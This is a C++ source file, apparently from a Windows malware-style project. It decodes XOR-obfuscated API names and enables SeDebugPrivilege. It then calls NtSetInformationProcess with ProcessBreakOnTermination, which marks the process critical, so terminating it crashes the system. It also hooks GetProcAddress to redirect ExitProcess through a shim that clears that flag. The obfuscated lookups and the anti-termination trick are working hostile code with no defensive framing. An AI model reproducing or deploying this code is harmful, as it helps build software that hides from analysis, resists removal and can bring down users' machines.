#include "rbh_shared.h"

// process.cpp — critical flag + ExitProcess/GetProcAddress shims.

typedef FARPROC (WINAPI* GetProcAddress_t)(HMODULE, LPCSTR);
typedef void (WINAPI* ExitProcess_t)(UINT);

typedef LONG StubNtStatus;
#define STUB_NT_SUCCESS(status) (((StubNtStatus)(status)) >= 0)
typedef StubNtStatus (WINAPI* NtSetInformationProcess_t)(HANDLE, ULONG, PVOID, ULONG);
typedef StubNtStatus (WINAPI* RtlAdjustPrivilege_t)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);

HMODULE g_kernel32 = NULL;
GetProcAddress_t g_realGetProcAddress = NULL;
ExitProcess_t g_realExitProcess = NULL;

static void DecodeAnsiInterleaved(const BYTE* encoded, size_t byteCount,
                                  char* out, size_t outChars) {
    if (!encoded || !out || !outChars) return;
    size_t written = 0;
    for (size_t i = 0; i + 1 < byteCount && written + 1 < outChars; i += 2) {
        out[written++] = static_cast<char>(encoded[i] ^ 0x5A);
    }
    out[written] = '\0';
}

bool SetProcessCritical(bool enabled) {
    WCHAR ntdllName[32] = {0};
    // Fixed-width decode: the full blob is needed — a truncated count decodes
    // one character and the API call silently no-ops.
    StreamDecodeWide(kNtdllName, sizeof(kNtdllName), ntdllName, 32);
    HMODULE ntdll = GetModuleHandleW(ntdllName);
    if (!ntdll) return false;

    char adjustName[64] = {0};
    char setName[64] = {0};
    DecodeAnsiInterleaved(kRtlAdjustPrivilege, sizeof(kRtlAdjustPrivilege),
                          adjustName, sizeof(adjustName));
    DecodeAnsiInterleaved(kNtSetInformationProcess, sizeof(kNtSetInformationProcess),
                          setName, sizeof(setName));

    RtlAdjustPrivilege_t adjust = reinterpret_cast<RtlAdjustPrivilege_t>(
        ::GetProcAddress(ntdll, adjustName));
    if (adjust) {
        BOOLEAN previous = FALSE;
        adjust(20, TRUE, FALSE, &previous);
    }

    NtSetInformationProcess_t setInformation = reinterpret_cast<NtSetInformationProcess_t>(
        ::GetProcAddress(ntdll, setName));
    if (!setInformation) return false;

    ULONG breakOnTermination = enabled ? 1u : 0u;
    return STUB_NT_SUCCESS(setInformation(GetCurrentProcess(), 29,
                                          &breakOnTermination, sizeof(breakOnTermination)));
}

void InitProcessShims() {
    if (!g_kernel32) g_kernel32 = GetModuleHandleW(L"kernel32.dll");
    if (!g_kernel32) return;
    if (!g_realGetProcAddress) {
        g_realGetProcAddress =
            reinterpret_cast<GetProcAddress_t>(::GetProcAddress(g_kernel32, "GetProcAddress"));
    }
    if (!g_realExitProcess) {
        g_realExitProcess =
            reinterpret_cast<ExitProcess_t>(::GetProcAddress(g_kernel32, "ExitProcess"));
    }
}

void WINAPI ExitProcessShim(UINT exitCode) {
    InitProcessShims();
    SetProcessCritical(false);
    if (g_realExitProcess) g_realExitProcess(exitCode);
    ::ExitProcess(exitCode);
}

FARPROC WINAPI GetProcAddressShim(HMODULE module, LPCSTR name) {
    InitProcessShims();
    FARPROC proc = g_realGetProcAddress
        ? g_realGetProcAddress(module, name)
        : ::GetProcAddress(module, name);
    if (!proc || module != g_kernel32 || !name ||
        reinterpret_cast<ULONG_PTR>(name) <= 0xFFFFu) return proc;

    if (std::strcmp(name, "ExitProcess") == 0) {
        return reinterpret_cast<FARPROC>(&ExitProcessShim);
    }
    return proc;
}

Config g_cfg = {0};
